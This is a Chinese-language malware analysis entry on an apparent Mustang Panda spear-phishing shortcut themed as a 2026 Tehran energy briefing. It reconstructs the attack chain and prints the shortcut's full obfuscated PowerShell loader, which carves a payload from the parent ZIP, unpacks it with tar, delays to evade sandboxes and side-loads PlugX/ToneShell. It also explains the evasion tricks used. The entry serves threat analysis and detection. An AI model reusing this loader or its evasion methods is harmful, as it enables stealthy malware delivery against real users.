# [sample] Mustang Panda 2026-05 德黑兰能源局势简报 LNK（偏移 795 切出 1.51 MB 归档与 tar 解包 ErsChk.exe 实样）

* **攻击类型**：APT 定向鱼叉攻击 · 地缘能源危机主题 LNK 快捷方式、无外联反搜父 ZIP 字节偏移切片提取载荷与白加黑 DLL 侧载
* **活跃时间与地区**：2026-05-24（首次捕获/归档） · 归属关联 Mustang Panda（Earth Preta）针对中东/德黑兰省能源基础设施议题关注目标的定向鱼叉投递 · 原文未披露具体发案数、受害单位数量与感染规模
* **涉事软件与样本**：伪装诱饵快捷方式 `Energy_Infrastructure_Situation_Note _Tehran_Province_2026.lnk`（`2,188` 字节，图标指向 `.\THB8b9i2y3DhpRH9W2ErvHlZ.pdf`） · 掩护 PDF 文档 `THB8b9i2y3DhpRH9W2ErvHlZ.pdf` · 威胁家族 `MustangPanda (Earth Preta)` · 执行宿主的系统白程序 `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` 与原生 `tar` · 切片中间文件 `%LOCALAPPDATA%\npbhwucj.lv`（`1,511,424` 字节） · 解包 GUID 目录及白加黑宿主 `%LOCALAPPDATA%\1HFJAOT7-21WC-0KRF-50GV-JW8KN1HPZC9K\ErsChk.exe`（关联侧载载荷 `PlugX` / `ToneShell`） · SHA-256：`a95e3857e2f32c2a9c23accadebc1ad6aabf73fed9d63c792d69122d9ec6726d` · 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/MustangPanda_(Earth_Preta)_a95e3857e2f3_a95e3857e2f32c2a9c23accadebc1ad6aabf73fed9d63c792d69122d9ec6726d.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/MustangPanda_(Earth_Preta)_a95e3857e2f32c2a.lnk`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：德黑兰能源基础设施局势报告主题鱼叉投递

* **行为序列与强迫交互**：
  1. 攻击者以中东能源地缘危机为诱饵，构造名为 `Energy_Infrastructure_Situation_Note _Tehran_Province_2026.zip` 的压缩归档，通过定向鱼叉邮件发送给目标群体。
  2. 压缩包内包含恶意快捷方式 `Energy_Infrastructure_Situation_Note _Tehran_Province_2026.lnk`（`2,188` 字节）与同级掩护文档 `THB8b9i2y3DhpRH9W2ErvHlZ.pdf`；快捷方式图标属性 `IconLocation` 指向 `.\THB8b9i2y3DhpRH9W2ErvHlZ.pdf`，在默认隐藏已知扩展名的资源管理器中伪装成常规 PDF 简报文件。
* **真实诱骗原话 / 界面文案**：

> **【伪装诱饵文件名】**
> * `"Energy_Infrastructure_Situation_Note _Tehran_Province_2026.lnk"`（“2026 年德黑兰省能源基础设施局势简报”）

#### 阶段 2：诱导双击快捷方式并隐藏窗口拉起 PowerShell

* **行为序列与强迫交互**：
  1. 受害者解压或打开压缩包后双击伪装简报快捷方式 `Energy_Infrastructure_Situation_Note _Tehran_Province_2026.lnk`。
  2. LNK 直接调用 `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`，并通过参数 `-w H`（隐藏窗口模式）在后台静默执行内嵌脚本，同时依赖同级掩护文档 `THB8b9i2y3DhpRH9W2ErvHlZ.pdf` 降低受害者警觉。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：零外联反搜 `$Home` 原始 ZIP 偏移 `795` 字节切片并调用原生 `tar` 解包

* **行为序列与强迫交互**：
  1. 隐蔽 PowerShell 脚本不请求任何外部下载 URL，而是直接在用户目录 `$Home` 下递归检索自身所属的原始压缩包：`(ls -Pa $Home -Re -in *'Energy_Infrastructure_Situation_Note _Tehran_Province_2026'.zip).fullname`。
  2. 脚本调用 `[System.IO.File]::OpenRead($cpufcotu)` 读入原始 ZIP 全量字节流，跳过前 `795` 字节偏移量（`$yyjsvord=795`），精准切出藏匿在 ZIP 结构内的 `1,511,424` 字节（约 `1.51 MB`）归档载荷。
  3. 借助大小写混淆与字符串拼接的 `'wRi'+'tEAl'+'L'+'bYt'+'Es'`（`WriteAllBytes`）方法，将切片载荷写入 `%LOCALAPPDATA%\npbhwucj.lv`，随即调用 Windows 系统原生命令 `taR -xvf $Env:LocalAppdata\npbhwucj.lv -C $Env:LocalAppdata` 将其解包至 GUID 风格目录 `1HFJAOT7-21WC-0KRF-50GV-JW8KN1HPZC9K`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：休眠规避动态扫描后启动 `ErsChk.exe` 侧载恶意 DLL

* **行为序列与强迫交互**：
  1. 解包完成后，脚本主动执行 `Sleep -Seconds 5` 休眠 5 秒，以规避短时自动化沙箱的即时进程行为监控。
  2. 休眠结束立即执行 `powershell $Env:LocalAppdata\1HFJAOT7-21WC-0KRF-50GV-JW8KN1HPZC9K\ErsChk.exe`，启动解包目录内的合法白程序 `ErsChk.exe`，通过 DLL 侧载（白加黑）加载恶意动态链接库并在内存中激活 `PlugX` / `ToneShell` 远控后门。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **LNK 结构与完整 UTF-16LE 命令行实样取证（实样 `a95e3857...lnk`，`2,188` 字节）**：
  * 文件头魔数为 `4c 00 00 00`（标准 Windows Shell Link Header），目标指向 `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`，图标路径 `IconLocation` 为 `.\THB8b9i2y3DhpRH9W2ErvHlZ.pdf`。
  * 实样内嵌完整 UTF-16LE `Arguments` 命令行如下：

```powershell
-w                   H    ";; $cpufcotu = (ls -Pa $Home -Re -in *'Energy_Infrastructure_Situation_Note _Tehran_Province_2026'.zip).fullname;$bbbxcti = [System.IO.File]::OpenRead($cpufcotu); ;$hwgccxmzh = New-Object byte[] $bbbxcti.Length;$bbbxcti.Read($hwgccxmzh, 0, $bbbxcti.Length);$bbbxcti.Close();$yyjsvord=795;;  ;;;;$oeqjdpk='wRi'+'tEAl'+'L'+'bYt'+'Es';[SysTem.IO.FIle]::$oeqjdpk($Env:LocalAppdata+'\\npbhwucj.lv', $hwgccxmzh[$yyjsvord..($yyjsvord+1511424-1)]);;taR -xvf $Env:LocalAppdata\npbhwucj.lv -C $Env:LocalAppdata;Sleep -Seconds 5;;powershell $Env:LocalAppdata\1HFJAOT7-21WC-0KRF-50GV-JW8KN1HPZC9K\ErsChk.exe;"
```

* **静态对抗特征**：
  * **零外联与反孤立沙箱机制**：`.lnk` 内部不携带任何 C2 或载荷下载 URL；若安全分析环境仅孤立投递 `.lnk` 而缺乏同级原始 `.zip` 归档，`$Home` 递归检索将失败，从而天然阻断二阶段载荷释放。
  * **原始 ZIP 字节偏移切片 + 系统原生工具链**：利用 `[System.IO.File]::OpenRead` 直接按绝对偏移 `795` 截取 `1,511,424` 字节并使用 Windows 内置 `tar -xvf` 解包，避开对 ZIP 内明文恶意 PE 附件的静态查杀。
  * **关键词拆分混淆与沙箱延迟**：通过 `'wRi'+'tEAl'+'L'+'bYt'+'Es'` 拆分与大小写随机化（`taR`、`SysTem.IO.FIle`）干扰命令行正则匹配，并辅以 `Sleep -Seconds 5` 延迟拉起白加黑宿主。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本档案基于 MalwareBazaar 捕获实样与本地静态取证整理，关联父级事件档案 `wiki/[APT攻击] APT Campaigns/[APT] Mustang Panda SmugX外交议程HTML走私ZIP诱点LNK侧加载PlugX.md`）
* **真实下载样本**：
  * MalwareBazaar：`https://bazaar.abuse.ch/sample/a95e3857e2f32c2a9c23accadebc1ad6aabf73fed9d63c792d69122d9ec6726d/`
  * 完整 SHA-256：`a95e3857e2f32c2a9c23accadebc1ad6aabf73fed9d63c792d69122d9ec6726d`
  * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/MustangPanda_(Earth_Preta)_a95e3857e2f3_a95e3857e2f32c2a9c23accadebc1ad6aabf73fed9d63c792d69122d9ec6726d.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/MustangPanda_(Earth_Preta)_a95e3857e2f32c2a.lnk`
  * 语料库离线归档路径：[a95e3857e2f32c2a9c23accadebc1ad6aabf73fed9d63c792d69122d9ec6726d.lnk](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/a95e3857e2f32c2a/a95e3857e2f32c2a9c23accadebc1ad6aabf73fed9d63c792d69122d9ec6726d.lnk)
